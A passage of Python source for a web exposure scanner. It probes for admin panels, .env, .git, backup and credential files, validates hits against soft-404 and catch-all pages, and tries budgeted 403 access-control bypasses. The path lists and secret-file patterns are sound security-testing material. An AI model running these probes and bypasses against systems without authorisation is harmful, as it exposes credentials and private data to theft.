        """401/403 on an exposure path: try a bypass (budgeted), else report 'path may exist'."""
        sev = rule["severity"]
        allowed = False
        if bypass_budget is not None and sev in ("critical", "high"):
            with _lk:
                if bypass_budget[0] > 0:
                    bypass_budget[0] -= 1
                    allowed = True
        if allowed:
            content_rule = {**rule, "matchers": [m for m in rule["matchers"] if m.get("type") != "status"]}

            def _valid(resp):
                if _looks_like_html(resp.content) and (_is_site_own_page(resp, brand) or _echoes_path(resp, path)):
                    return False
                return _eval_rule(resp, content_rule, scrub)
            byp = _try_403_bypass(base_url, path, validate=_valid)
            if byp:
                how = byp["technique"] + (f" ({list(byp['headers'])[0]})" if byp.get("headers") else "")
                return make(rule, r, byp["url"], path, method, port, name=f"{rule['name']} (403 bypass: {byp['technique']})",
                            status=200, size=byp["size"],
                            description=(f"{path} answers {r.status_code}, but {byp['variant']} returns it "
                                         f"({byp['size']} bytes) using {how}. The access rule and the backend "
                                         f"read the path differently."))
        return make(rule, r, url, path, method, port,
                    name=rule["name"] + " (access forbidden — path may exist)",
                    severity="info" if sev in ("critical", "high") else "low",
                    description=f"HTTP {r.status_code} — access blocked (not confirmed exposed)")

    def run(item):
        key, group = item
        method, path, port, hdrs, body, follow, schemes, raw = key
        host = f"{host_only}:{port}" if port else domain
        for scheme in schemes:
            base_url = f"{scheme}://{host}"
            url = base_url + path
            try:
                h = dict(H)
                h.update(dict(hdrs))
                if raw:
                    r = _raw_request(method, url, headers=h, body=body or None, timeout=timeout, follow=follow)
                else:
                    r = requests.request(method, url, headers=h, data=body or None,
                                         timeout=timeout, verify=False, allow_redirects=follow)
            except Exception:
                continue
            root = path.split("?")[0] == "/"
            if not ((path == "/") or port or all(g.get("root_ok") for g in group)):
                if base_sigs and _is_catchall(r, base_sigs, path):
                    return
                if _looks_soft_404(r):
                    return
            # The site's own routing/search page answering for this path is not
            # product evidence (e.g. GitHub serves "phpMyAdmin · GitHub" for
            # /phpmyadmin/). Not for the root path: the brand is derived FROM
            # the homepage, so every "/" rule would be suppressed.
            own = (not root) and _is_site_own_page(r, brand)
            out = []
            for rule in group:
                if own and not rule.get("own_page_ok"):
                    continue
                scrub = scrub_for(rule)
                if rule.get("on_blocked") and severities is None and r.status_code in (401, 403):
                    out.append(blocked(rule, r, url, path, method, port, base_url, scrub))
                    continue
                if rule.get("on_5xx") and r.status_code == 500:
                    out.append(make(rule, r, url, path, method, port, name=rule["name"] + " (server error)",
                                    severity="low", description="HTTP 500 — server error triggered"))
                    continue
                if rule.get("usable") and not usable(r):
                    continue
                if not _eval_rule(r, rule, scrub):
                    continue
                # some flaws only exist when a feature is on (HTTP/2 for
                # NGINX2Root): check it before reporting
                if rule.get("requires_h2") and not _supports_alpn(domain, port or 443, "h2"):
                    continue
                v = None
                ex = rule.get("extract")
                if ex:
                    m = _re.search(ex["regex"], _resp_part(r, ex.get("part", "body")) or "")
                    v = m.group(1) if m else ex.get("default")
                    if v is None:
                        continue
                out.append(make(rule, r, url, path, method, port, v=v))
            with _lk:
                findings.extend(out)
            return

    with concurrent.futures.ThreadPoolExecutor(max_workers=25) as ex:
        list(ex.map(run, groups.items()))

    # path fallbacks of one check report once: the first rule in list order wins
    best = {}
    for f in findings:
        g = f.get("_group")
        if g and (g not in best or f["_order"] < best[g]["_order"]):
            best[g] = f
    out = [f for f in findings if not f.get("_group") or best.get(f["_group"]) is f]
    for f in out:
        f.pop("_group", None)
        f.pop("_order", None)
    return out


def _rule_scrub(rule, domain=None):
    """
    Build the set of strings to strip from a response before matching a rule.

    The requested path is removed so a server echoing the URL back cannot
    satisfy a product matcher. But a token the rule itself lists as evidence is
    NOT a path echo — it is the product name, and for real products the path and
    the product name are legitimately the same (/transmission/web/ -> the word
    "Transmission"). Scrubbing those made fourteen rules impossible to fire,
    including docker-api and graphql-introspection, which is why the live lab
    only ever reported 18 of 20 expected hits.

    Path echoes are still caught: the full path forms and any segment that is
    not claimed as evidence are stripped, and _is_site_own_page separately
    rejects the target's own templated pages.
    """
    from urllib.parse import quote as _q
    p = rule.get("path", "") or ""
    scrub = {p, p.strip("/"), _q(p), p.lower()}
    if domain:
        scrub.add(domain)
    for seg in p.strip("/").split("/"):
        if len(seg) >= 8:
            scrub.add(seg)
    scrub = {s for s in scrub if s and len(s) >= 5}

    evidence = []
    for m in rule.get("matchers", []):
        if m.get("type") == "word":
            evidence += [str(w).lower() for w in (m.get("words") or [])]
    if not evidence:
        return scrub
    keep = set()
    for s in scrub:
        sl = s.lower()
        if any(sl in w or w in sl for w in evidence):
            continue          # the rule matches on this: it is evidence, not an echo
        keep.add(s)
    return keep


def _page_title(r, n=200_000):
    """
    Return the <title> (and first <h1>) text of a response.

    The window is large because real pages often carry a huge <head> full of
    preload/meta tags before the title — GitHub's sits ~17 KB in, so a small
    window silently returned nothing and defeated the echo checks.
    """
    import re as _re
    try:
        head = (r.text or "")[:n]
    except Exception:
        return ""
    out = []
    for pat in (r'<title[^>]*>(.{0,200}?)</title>', r'<h1[^>]*>(.{0,200}?)</h1>'):
        m = _re.search(pat, head, _re.I | _re.S)
        if m:
            out.append(_re.sub(r'<[^>]+>', ' ', m.group(1)))
    return " ".join(out).strip()


def _echoes_path(r, path):
    """
    True if the page merely reflects the requested path back at us.

    Sites with catch-all routing (search pages, SPAs, CMS 'did you mean'
    handlers) answer /phpmyadmin/ with a 200 page titled "phpMyAdmin · Site".
    Matching a product name in that page is a false positive — the product is
    not installed, the path is just being echoed.
    """
    title = _page_title(r).lower()
    if not title:
        return False
    for seg in (path or "").strip("/").replace(".", "/").split("/"):
        seg = seg.strip().lower()
        if len(seg) >= 4 and seg in title:
            return True
    return False


def _site_brand(domain, homepage_resp=None):
    """Brand token from the homepage <title>, used to spot the site's own pages."""
    if homepage_resp is not None:
        t = _page_title(homepage_resp)
        if t:
            import re as _re
            parts = [p.strip() for p in _re.split(r'[·|\-–—:]', t) if p.strip()]
            if parts:
                cand = min(parts, key=len)
                if 3 <= len(cand) <= 30:
                    return cand.lower()
    return (domain.split(".")[0] or "").lower()


def _is_site_own_page(r, brand):
    """
    True if the response is one of the site's own templated pages.

    If a probe for /phpmyadmin/ returns a page whose title carries the site's
    brand ("phpMyAdmin · GitHub"), it is the target's own routing/search page,
    not an exposed third-party product.
    """
    if not brand or len(brand) < 3:
        return False
    return brand in _page_title(r).lower()


def _looks_soft_404(r):
    """
    True if a 200-OK response is really a 'not found' page.

    Many sites (SPAs, e-commerce platforms, custom error handlers) answer every
    unknown path with HTTP 200 and a friendly 404 page. Without this check a
    scanner treats those as real hits — the classic cause of phantom findings.
    """
    try:
        if r.status_code != 200:
            return False
        head = (r.text or "")[:4000]
    except Exception:
        return False
    import re as _re
    NOTFOUND = (r'404|not[\s\-]?found|page (?:not found|introuvable|non trouv)|'
                r'no s?e encontr|nicht gefunden|doesn.?t exist|does not exist|'
                r'page unavailable|oops|sorry')
    # Only trust prominent locations — <title> and headings — so a stray "404"
    # somewhere in a legitimate page body never trips this.
    for pat in (r'<title[^>]*>(.{0,120}?)</title>',
                r'<h1[^>]*>(.{0,120}?)</h1>',
                r'<h2[^>]*>(.{0,120}?)</h2>'):
        for m in _re.finditer(pat, head, _re.I | _re.S):
            if _re.search(NOTFOUND, m.group(1), _re.I):
                return True
    return False


def _path_variants(path):
    """All textual forms of a request path, so they can be scrubbed from a
    response before matching product names (a path echo is not evidence)."""
    out = set()
    if not path:
        return out
    from urllib.parse import quote as _q
    p = path.strip()
    out.update({p, p.strip("/"), _q(p), _q(p).lower(), p.lower(), p.replace("/", "")})
    for seg in p.strip("/").replace(".", "/").split("/"):
        if len(seg) >= 3:
            out.add(seg)
            out.add(seg.lower())
    return {v for v in out if len(v) >= 3}


def _extract_version(banner, service):
    """Extract software name + version from a service banner string."""
    if not banner:
        return ""
    import re as _re
    patterns = [
        # SSH: "SSH-2.0-OpenSSH_8.2p1"
        (_re.search(r'SSH-[\d.]+-(\S+)', banner), lambda m: m.group(1)),
        # HTTP Server header: "Server: Apache/2.4.41"
        (_re.search(r'Server:\s*([^\s|]+)', banner, _re.I), lambda m: m.group(1)[:60]),
        # FTP: "220 ProFTPD 1.3.5e"
        (_re.search(r'220[- ](.+?)(?:\s*\||\s*$)', banner), lambda m: m.group(1)[:60]),
        # SMTP: "220 mail.example.com ESMTP Postfix"
        (_re.search(r'ESMTP\s+(\S+)', banner, _re.I), lambda m: "SMTP/" + m.group(1)),
        # Generic: "nginx/1.18.0" or "Apache/2.4.41"
        (_re.search(r'(nginx|apache|lighttpd|iis|tomcat|jetty|gunicorn|uwsgi|caddy)[/\s]+([\d.]+)', banner, _re.I),
         lambda m: f"{m.group(1)}/{m.group(2)}"),
        # MySQL: "5.7.32-log"
        (_re.search(r'(\d+\.\d+\.\d+[^\s|]*)', banner), lambda m: m.group(1)[:30]),
    ]
    for match, extractor in patterns:
        if match:
            try:
                return extractor(match)
            except Exception:
                pass
    # Fallback: return first meaningful word
    words = banner.split()
    if words and len(words[0]) > 2:
        return words[0][:40]
    return ""


# ═══════════════════════════════════════════════════════════════
# MODULE: TECH
# ═══════════════════════════════════════════════════════════════

def scan_tech(domain):
    if not HAS_REQUESTS:
        return {"error": "requests required"}

    resp = None
    for scheme in ["https", "http"]:
        try:
            resp = requests.get(f"{scheme}://{domain}", timeout=10, allow_redirects=True,
                                headers={"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36"})
            break
        except Exception:
            continue
    if not resp:
        return {"error": "cannot connect"}

    body = resp.text[:80000]
    hdrs = str(resp.headers).lower()
    combined = body + hdrs
    detected = {}

    categories = {
        # Product names are prose, not evidence -- see the note in
        # _whatweb_python. Patterns here match asset paths, JS globals and
        # headers; ("h", ...) restricts a pattern to headers and cookies.
        "CMS": {"WordPress": [r'/wp-content/', r'/wp-includes/', r'wp-json'],
                 "Drupal": [r'sites/default/files', r'Drupal\.settings', r'/misc/drupal\.js'],
                 "Joomla": [r'/media/jui/', r'/components/com_', r'/media/system/js/',
                            ("b", r'name=["\']generator["\'][^>]*Joomla')],
                 "Shopify": [r'cdn\.shopify\.com'], "Wix": [r'static\.wixstatic\.com'],
                 "Squarespace": [r'static\.squarespace\.com'],
                 "Webflow": [r'assets[\-.]website\.files\.com', r'\.webflow\.io'],
                 "Magento": [r'Mage\.Cookies', r'/skin/frontend/', r'var BLANK_URL']},
        "Frontend": {"React": [r'react\.production', r'react-dom'], "Vue.js": [r'vue\.js', r'Vue\.component'],
                     "Angular": [r'ng-app', r'ng-version'], "jQuery": [r'jquery'], "Next.js": [r'__NEXT_DATA__'],
                     "Nuxt.js": [r'__NUXT__'], "Bootstrap": [r'bootstrap\.min'], "Tailwind": [r'tailwindcss']},
        "CDN": {"Cloudflare": [("h", r'cf-ray'), ("h", r'cf-cache-status')],
                "AWS CloudFront": [r'cloudfront\.net', ("h", r'X-Amz-Cf-Id')],
                "Fastly": [("h", r'Fastly-|X-Served-By:\s*cache-'), r'fastly\.net'],
                "Vercel": [r'vercel\.app', ("h", r'x-vercel-')],
                "Netlify": [r'netlify\.app', ("h", r'x-nf-request-id')]},
        "Analytics": {"Google Analytics": [r'google-analytics\.com', r'gtag\('], "Facebook Pixel": [r'connect\.facebook\.net'],
                      "Hotjar": [r'static\.hotjar\.com'], "Segment": [r'cdn\.segment\.com']},
        "Security": {"Cloudflare WAF": [("h", r'cf-ray')],
                     "reCAPTCHA": [r'google\.com/recaptcha', r'grecaptcha'],
                     "hCaptcha": [r'hcaptcha\.com'],
                     "Sucuri WAF": [("h", r'x-sucuri-id|x-sucuri-cache'), r'sucuri\.net'],
                     "Imperva": [("h", r'incap_ses|visid_incap|X-Iinfo'), r'/_Incapsula_Resource']},
    }

    header_blob = _header_lines(resp.headers,
                                resp.cookies.get_dict()
                                if hasattr(resp.cookies, "get_dict") else None)

    def _hit(pattern):
        if isinstance(pattern, tuple):
            scope, pat = pattern
            return re.search(pat, header_blob if scope == "h" else body, re.IGNORECASE)
        return re.search(pattern, combined, re.IGNORECASE)

    for cat, techs in categories.items():
        found = []
        for name, patterns in techs.items():
            for p in patterns:
                if _hit(p):
                    found.append(name); break
        if found:
            detected[cat] = found

    srv = resp.headers.get("Server", "")
    if srv:
        detected["Server"] = [srv]
    pb = resp.headers.get("X-Powered-By", "")
    if pb:
        detected["Runtime"] = [pb]

    return detected


# ═══════════════════════════════════════════════════════════════
# MODULE: GEO
# ═══════════════════════════════════════════════════════════════

def scan_geo(domain):
    ips = resolve(domain)
    if not ips["v4"]:
        return {"error": "cannot resolve"}
    ip = ips["v4"][0]
    r = req(f"http://ip-api.com/json/{ip}?fields=status,country,countryCode,regionName,city,zip,lat,lon,timezone,isp,org,as,asname,reverse,hosting")
    if not r:
        return {"error": "geo API unreachable"}
    try:
        d = r.json()
        if d.get("status") != "success":
            return {"error": "lookup failed"}
        return {
            "ip": ip, "hostname": d.get("reverse", ""), "country": d.get("country", ""),
            "country_code": d.get("countryCode", ""),
            "flag": "".join(chr(0x1F1E6+ord(c)-ord('A')) for c in (d.get("countryCode","") or "").upper() if c.isalpha()) if len((d.get("countryCode","") or ""))==2 else "",
            "region": d.get("regionName", ""),
            "city": d.get("city", ""), "lat": d.get("lat"), "lon": d.get("lon"),
            "timezone": d.get("timezone", ""), "isp": d.get("isp", ""),
            "org": d.get("org", ""), "asn": d.get("as", ""),
            "is_hosting": d.get("hosting", False),
        }
    except Exception:
        return {"error": "parse error"}


# ═══════════════════════════════════════════════════════════════
# MODULE: ROBOTS
# ═══════════════════════════════════════════════════════════════

def _get_any_scheme(domain, path, timeout=10, allow_redirects=True):
    """
    Fetch a path over HTTPS, falling back to HTTP, tolerating invalid certs.

    Modules that hard-coded `https://` with certificate verification silently
    returned nothing for HTTP-only hosts and for hosts with self-signed or
    expired certificates — exactly the targets a scanner most needs to inspect.
    """
    if not HAS_REQUESTS:
        return None
    H = {"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36"}
    for scheme in ("https", "http"):
        try:
            return requests.get(f"{scheme}://{domain}{path}", timeout=timeout,
                                headers=H, verify=False, allow_redirects=allow_redirects)
        except Exception:
            continue
    return None


def scan_robots(domain):
    results = {"robots": None, "security_txt": None, "sitemaps": []}
    if not HAS_REQUESTS:
        return results

    try:
        r = _get_any_scheme(domain, "/robots.txt", timeout=10)
        if r is not None and r.status_code == 200 and r.text.strip():
            disallowed = []
            sitemaps = []
            sensitive_kw = ["admin", "login", "api", "config", "backup", "db", "private", "secret",
                            "internal", "panel", "dashboard", "wp-admin", "cpanel", "phpmyadmin",
                            ".env", ".git", "debug", "cgi-bin", "server-status", "xmlrpc"]
            allowed   = []
            skip_ext  = ('.css','.js','.png','.jpg','.jpeg','.gif','.svg','.ico','.woff','.woff2','.ttf','.eot','.map')
            for line in r.text.strip().split("\n"):
                line = line.strip()
                ll = line.lower()
                if ll.startswith("disallow:"):
                    path = line.split(":", 1)[1].strip()
                    if path and not any(path.lower().endswith(e) for e in skip_ext):
                        is_sensitive = any(k in path.lower() for k in sensitive_kw)
                        disallowed.append({"path": path, "sensitive": is_sensitive})
                elif ll.startswith("allow:"):
                    path = line.split(":", 1)[1].strip()
                    if path and path != "/" and not any(path.lower().endswith(e) for e in skip_ext):
                        allowed.append({"path": path, "interesting": any(k in path.lower() for k in sensitive_kw)})
                elif ll.startswith("sitemap:"):
                    sitemaps.append(line[line.lower().index("sitemap:") + 8:].strip())
            results["robots"] = {"disallowed": disallowed, "allowed": allowed, "count": len(disallowed)}
            results["sitemaps"] = sitemaps
    except Exception:
        pass

    for path in ["/.well-known/security.txt", "/security.txt"]:
        try:
            r = _get_any_scheme(domain, path, timeout=8)
            if r.status_code == 200 and "contact" in r.text.lower():
                results["security_txt"] = {"path": path, "content": r.text[:500]}
                break
        except Exception:
            pass

    return results


# ═══════════════════════════════════════════════════════════════
# SHARED: CATCH-ALL / WAF BASELINE DETECTION
# ═══════════════════════════════════════════════════════════════
# Many hosts (WAF, SPA, catch-all vhosts) return the SAME response — a generic
# 403/404 error page or the homepage — for *every* path. Without fingerprinting
# that behaviour first, every probed path looks like a "finding". These helpers
# probe a few random non-existent paths and record their (status, size) so real
# scanners can suppress responses that merely echo the catch-all.

def _catchall_baseline(domain, prefix="/", n=3, timeout=6):
    """
    Shared per scan: the vuln scanner's four layers, the CMS module and the
    panels module each built their own baseline (five sets of random-path
    probes per scan). One per (host, prefix) is enough.
    """
    return _once(("baseline", (domain or "").lower(), prefix),
                 lambda: _catchall_baseline_raw(domain, prefix, n, timeout))


def _catchall_baseline_raw(domain, prefix="/", n=3, timeout=6):
    """
    Probe random non-existent paths and record how the host answers them.

    Returns a dict with the observed statuses and raw body sizes. Sizes are kept
    raw (not bucketed) because error pages usually echo the requested path back,
    so two catch-all responses differ by a few bytes — matching therefore uses a
    tolerance rather than an exact bucket, which previously let dozens of
    identical 403 pages through as separate "findings".
    """
    import random as _rnd
    import string as _s
    base = {"statuses": set(), "sizes": [], "redirect": False, "samples": [],
            "qs_statuses": set(), "qs_sizes": [], "qs_samples": []}
    if not HAS_REQUESTS:
        return base
    UA = {"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36"}

    def _rand(k=16):
        return "".join(_rnd.choices(_s.ascii_lowercase + _s.digits, k=k))

    for scheme in ("https", "http"):
        got = False
        for _ in range(n):
            rnd = prefix.rstrip("/") + "/" + _rand()
            try:
                r = requests.get(f"{scheme}://{domain}{rnd}", timeout=timeout, verify=False,
                                 allow_redirects=False, headers=UA)
                base["statuses"].add(r.status_code)
                base["sizes"].append(len(r.content))
                if r.status_code in (301, 302, 307, 308):
                    base["redirect"] = True
                try:
                    base["samples"].append((r.text or "")[:600])
                except Exception:
                    pass
                got = True
            except Exception:
                pass
        if not got:
            continue
        # Second baseline: the ROOT with a meaningless query string. Probe paths
        # like /?view=log or /?query=SHOW%20DATABASES do not address a file at
        # all — the server answers them with its homepage. Without this baseline
        # every such check "finds" something on every site that has a homepage.
        if prefix in ("", "/"):
            for _ in range(2):
                try:
                    r = requests.get(f"{scheme}://{domain}/?{_rand(8)}={_rand(8)}",
                                     timeout=timeout, verify=False,
                                     allow_redirects=False, headers=UA)
                    base["qs_statuses"].add(r.status_code)
                    base["qs_sizes"].append(len(r.content))
                    try:
                        base["qs_samples"].append((r.text or "")[:600])
                    except Exception:
                        pass
                except Exception:
                    pass
        break   # one working scheme is enough
    return base


def _is_root_query_echo(r, path, base):
    """
    True if a root-with-query probe just got the host's homepage back.

    Paths such as /?view=log or /?pp=env name no resource: any server returns
    its index page. Comparing against the ordinary random-path baseline does not
    help, because a 404 page and the homepage are different responses — this
    needs the homepage baseline collected alongside it.
    """
    if not base or not base.get("qs_sizes"):
        return False
    p = (path or "")
    if "?" not in p:
        return False
    if p.split("?")[0].strip("/") != "":
        return False          # a real path that happens to carry a query string
    try:
        if r.status_code not in base["qs_statuses"]:
            return False
        size = len(r.content)
        for bs in base["qs_sizes"]:
            if abs(size - bs) <= max(256, bs * 0.15):
                return True
        txt = (r.text or "")[:600]
        for sample in base.get("qs_samples", []):
            if txt and sample and _similar(txt, sample) > 0.85:
                return True
    except Exception:
        pass
    return False


def _is_catchall(r, base, path=None):
    """
    True if response r is just the host's generic answer for any path.

    Matches on status + body size within a tolerance (path echoes change the
    length slightly), or on near-identical body text. When `path` is a bare
    query on the root, the homepage baseline is used instead.
    """
    try:
        if path and _is_root_query_echo(r, path, base):
            return True
        if not base or not base.get("sizes"):
            return False
        if r.status_code in (301, 302, 307, 308) and base.get("redirect"):
            return True
        if r.status_code not in base["statuses"]:
            return False
        size = len(r.content)
        try:
            txt = (r.text or "")[:600]
        except Exception:
            txt = ""
        samples = list(base.get("samples") or [])
        for n, bs in enumerate(base["sizes"]):
            # Within the larger of 256 bytes or 15%, an answer may be the same
            # page with an echoed path, a timestamp or a CSRF token in it. On a
            # small catch-all page that window swallowed every small file: a
            # site answering unknown paths with a 19-byte page hid its 222-byte
            # .env, its .git/config and its backup.sql. So outside a tight
            # margin the text has to look like the catch-all page as well.
            if abs(size - bs) <= max(256, bs * 0.15):
                if abs(size - bs) <= max(16, bs * 0.05):
                    return True
                sample = samples[n] if n < len(samples) else ""
                if txt and sample and _similar(txt, sample[:600]) > 0.6:
                    return True
        # fall back to comparing the body text itself
        for sample in samples:
            if txt and sample and _similar(txt, sample[:600]) > 0.85:
                return True
    except Exception:
        pass
    return False


def _similar(a, b):
    """Cheap similarity ratio between two short strings (0..1)."""
    try:
        import difflib
        return difflib.SequenceMatcher(None, a, b).quick_ratio()
    except Exception:
        return 0.0


def _body_fp(r, path=""):
    """
    Content fingerprint of a response, used to spot pages that are byte-for-byte
    the same generic template. The requested path and digits are removed first so
    a catch-all page that echoes the URL still fingerprints identically.
    """
    import hashlib
    import re as _re
    try:
        txt = (r.text or "")[:1200]
    except Exception:
        return ""
    if path:
        for v in {path, path.strip("/")}:
            if v and len(v) >= 3:
                txt = txt.replace(v, " ")
    txt = _re.sub(r'\d+', '#', txt)
    txt = _re.sub(r'\s+', ' ', txt).strip().lower()
    return hashlib.md5(txt.encode("utf-8", "replace")).hexdigest()


def _drop_uniform_findings(findings, key_status="status", key_size="size", min_group=4):
    """
    Safety net for catch-all hosts: drop findings that are all the *same page*.

    Grouping is by content fingerprint when available — grouping purely on
    response size wrongly discarded genuine small files (a 103-byte .git/config
    and an 85-byte .htpasswd look "uniform" by size but are entirely different
    documents). Size grouping is only used as a fallback, and then only for a
    large group whose sizes are nearly identical.
    """
    if not findings or len(findings) < min_group:
        return findings

    drop = set()

    # Preferred: identical content fingerprints = one generic template page
    fps = {}
    for f in findings:
        fp = f.get("body_fp")
        if fp:
            fps.setdefault(fp, []).append(f)
    for fp, items in fps.items():
        if len(items) >= min_group:
            for f in items:
                drop.add(id(f))

    # Fallback for findings without a fingerprint: require a big group with
    # near-identical sizes (±2%), which real, distinct files never produce.
    unfingerprinted = [f for f in findings if not f.get("body_fp")]
    if len(unfingerprinted) >= max(8, min_group):
        groups = {}
        for f in unfingerprinted:
            st, sz = f.get(key_status), f.get(key_size)
            if st in (None, "") or not isinstance(sz, int):
                continue
            groups.setdefault(st, []).append((sz, f))
        for st, items in groups.items():
            if len(items) < 8:
                continue
            sizes = sorted(s for s, _ in items)
            median = sizes[len(sizes) // 2]
            uniform = [f for s, f in items if abs(s - median) <= max(16, median * 0.02)]
            if len(uniform) >= 8:
                for f in uniform:
                    drop.add(id(f))

    return [f for f in findings if id(f) not in drop]


def _looks_like_html(content):
    """True if the body is an HTML page (so NOT a raw config/source/backup file)."""
    try:
        head = (content[:512] if isinstance(content, (bytes, bytearray)) else content[:512].encode("utf-8", "ignore")).lstrip().lower()
        return head.startswith(b"<!doctype") or head.startswith(b"<html") or b"<head" in head[:200] or b"<body" in head[:300]
    except Exception:
        return False


# Markers proving a raw sensitive file is genuinely exposed (not a 200 error page)
_RAWFILE_MARKERS = {
    ".git/config": [b"[core]", b"repositoryformatversion"],
    ".git/head": [b"ref:"],
    ".git/commit_editmsg": [],
    ".git/index": [b"DIRC"],
    ".git/logs": [b" commit", b" clone", b"@"],
    ".svn/entries": [b"svn", b"dir"],
    ".svn/wc.db": [b"SQLite format"],
    ".hg/hgrc": [b"[paths]", b"[ui]", b"default ="],
    ".htpasswd": [b":$", b":{", b":$apr1$"],
    ".env": [b"=", b"APP_", b"DB_", b"SECRET", b"KEY"],
    "wp-config": [b"DB_NAME", b"DB_PASSWORD", b"<?php", b"AUTH_KEY"],
    ".sql": [b"INSERT INTO", b"CREATE TABLE", b"DROP TABLE", b"-- "],
    ".ds_store": [b"Bud1", b"\x00\x00\x00\x01Bud1"],
    "backup": [b"PK\x03\x04", b"\x1f\x8b", b"SQLite", b"INSERT INTO", b"CREATE TABLE"],
}


# Extensions that name a file on disk rather than a page an app renders.
_RAWFILE_EXT = (
    ".env", ".yml", ".yaml", ".json", ".ini", ".conf", ".cfg", ".config",
    ".properties", ".sql", ".bak", ".old", ".orig", ".swp", ".log", ".pem",
    ".key", ".crt", ".p12", ".pfx", ".sqlite", ".db", ".dump", ".tar", ".gz",
    ".zip", ".rar", ".7z", ".npmrc", ".s3cfg", ".netrc", ".pgpass", ".toml",
    ".lock", ".xml", ".txt.bak", ".inc", ".dist",
)


def _is_rawfile_path(path):
    """
    True if the path names a file whose contents would be served raw.

    Used to reject HTML answers for such a path: a rendered page returned where a
    .env or .s3cfg was requested is the app's own routing, never the file.
    """
    p = (path or "").lower().split("?")[0].split("#")[0]
    if not p:
        return False
    if p.endswith("/"):
        return False         # a directory: an "Index of /…" listing is real HTML
    if any(tok in p for tok in (
            "/.git", "/.svn", "/.hg", ".htpasswd", ".htaccess", ".env", "wp-config",
            ".ds_store", "backup", "dump", ".sql", ".bak", "database", "db.sqlite",
            "/.aws", "config.php.bak", "credentials", "id_rsa", "id_dsa", "id_ecdsa")):
        return True
    base = p.rstrip("/").rsplit("/", 1)[-1]
    if base.startswith(".") and len(base) > 1:
        return True          # dotfile: .npmrc, .s3cfg, .flowconfig, .remote-sync.json
    return base.endswith(_RAWFILE_EXT)


def _rawfile_validated(path, content):
    """For raw-file paths, require file-specific markers so a 200 error/HTML
    page is not mistaken for real exposure. Returns True if it looks genuine."""
    p = path.lower()
    raw_hint = _is_rawfile_path(path)
    if not raw_hint:
        return True   # not a raw-file path — no special validation needed
    body = content if isinstance(content, (bytes, bytearray)) else content.encode("utf-8", "ignore")
    if _looks_like_html(body):
        return False   # HTML page served instead of the raw file → false positive
    for key, markers in _RAWFILE_MARKERS.items():
        if key in p and markers:
            return any(mk in body for mk in markers)
    return True   # raw-ish path, non-HTML body, no strict markers defined → accept


# ═══════════════════════════════════════════════════════════════
# MODULE: SENSITIVE ENDPOINTS (50+ known paths)
# ═══════════════════════════════════════════════════════════════

def scan_endpoints(domain):
    """
    Probe 55+ well-known sensitive endpoints across categories:
    admin panels, config files, debug interfaces, API docs,
    frameworks, cloud metadata, CI/CD, monitoring, backups.
    Returns only those that respond (not 404).
    """
    if not HAS_REQUESTS:
        return {"error": "requests required"}

    ENDPOINTS = [
        # ── Admin & Login panels ──
        ("/admin/",                    "Admin Panel",          "high"),
        ("/admin/login",               "Admin Login",          "high"),
        ("/administrator/",            "Administrator Panel",  "high"),
        ("/wp-admin/",                 "WordPress Admin",      "high"),
        ("/wp-login.php",              "WordPress Login",      "medium"),
        ("/phpmyadmin/",               "phpMyAdmin",           "critical"),
        ("/phpmyadmin/index.php",      "phpMyAdmin Index",     "critical"),
        ("/adminer.php",               "Adminer DB Tool",      "critical"),
        ("/adminer/",                  "Adminer DB Tool",      "critical"),
        ("/pma/",                      "phpMyAdmin (pma)",     "critical"),
        ("/cpanel/",                   "cPanel",               "critical"),
        ("/webmail/",                  "Webmail",              "medium"),
        ("/manager/html",              "Tomcat Manager",       "critical"),
        ("/manager/status",            "Tomcat Status",        "high"),
        ("/jenkins/",                  "Jenkins CI",           "high"),
        ("/jenkins/login",             "Jenkins Login",        "high"),
        ("/grafana/",                  "Grafana Dashboard",    "high"),
        ("/kibana/",                   "Kibana Dashboard",     "high"),
        ("/solr/",                     "Apache Solr",          "high"),
        # ── Config & Secrets ──
        ("/.env",                      ".env File",            "critical"),
        ("/.env.local",                ".env.local",           "critical"),
        ("/.env.production",           ".env.production",      "critical"),
        ("/.env.backup",               ".env.backup",          "critical"),
        ("/config.php",                "config.php",           "critical"),
        ("/configuration.php",         "Joomla Config",        "critical"),
        ("/wp-config.php.bak",         "WP Config Backup",     "critical"),
        ("/wp-config.php~",            "WP Config Backup ~",   "critical"),
        ("/database.yml",              "Rails DB Config",      "critical"),
        ("/application.yml",           "App Config YAML",      "high"),
        ("/settings.py",               "Django Settings",      "high"),
        ("/config.json",               "config.json",          "high"),
        ("/config.xml",                "config.xml",           "medium"),
        # ── Source Control ──
        ("/.git/config",               ".git Config",          "critical"),
        ("/.git/HEAD",                 ".git HEAD",            "critical"),
        ("/.git/COMMIT_EDITMSG",       ".git Commit Msg",      "high"),
        ("/.svn/entries",              "SVN Entries",          "high"),
        ("/.hg/",                      "Mercurial Repo",       "high"),
        # ── Backups & Dumps ──
        ("/backup.sql",                "SQL Backup",           "critical"),
        ("/dump.sql",                  "SQL Dump",             "critical"),
        ("/backup.zip",                "Backup ZIP",           "critical"),
        ("/backup.tar.gz",             "Backup TAR",           "critical"),
        ("/db.sqlite",                 "SQLite DB",            "critical"),
        ("/database.sql",              "Database SQL",         "critical"),
        # ── Debug & Info ──
        ("/phpinfo.php",               "phpinfo()",            "high"),
        ("/info.php",                  "phpinfo (info.php)",   "high"),
        ("/test.php",                  "test.php",             "medium"),
        ("/server-status",             "Apache server-status", "medium"),
        ("/server-info",               "Apache server-info",   "medium"),
        ("/_profiler/",                "Symfony Profiler",     "high"),
        ("/debug/",                    "Debug Endpoint",       "high"),
        ("/trace",                     "Trace Endpoint",       "medium"),
        # ── API & Documentation ──
        ("/api/",                      "API Root",             "info"),
        ("/api/v1/",                   "API v1",               "info"),
        ("/api/v2/",                   "API v2",               "info"),
        ("/graphql",                   "GraphQL Endpoint",     "medium"),
        ("/graphiql",                  "GraphiQL IDE",         "high"),
        ("/swagger-ui.html",           "Swagger UI",           "medium"),
        ("/swagger-ui/",               "Swagger UI Alt",       "medium"),
        ("/api-docs",                  "OpenAPI Docs",         "medium"),
        ("/api-docs.json",             "OpenAPI JSON",         "medium"),
        ("/.well-known/openid-configuration", "OIDC Config",  "info"),
        ("/.well-known/jwks.json",     "JWKS (JWT Keys)",      "medium"),
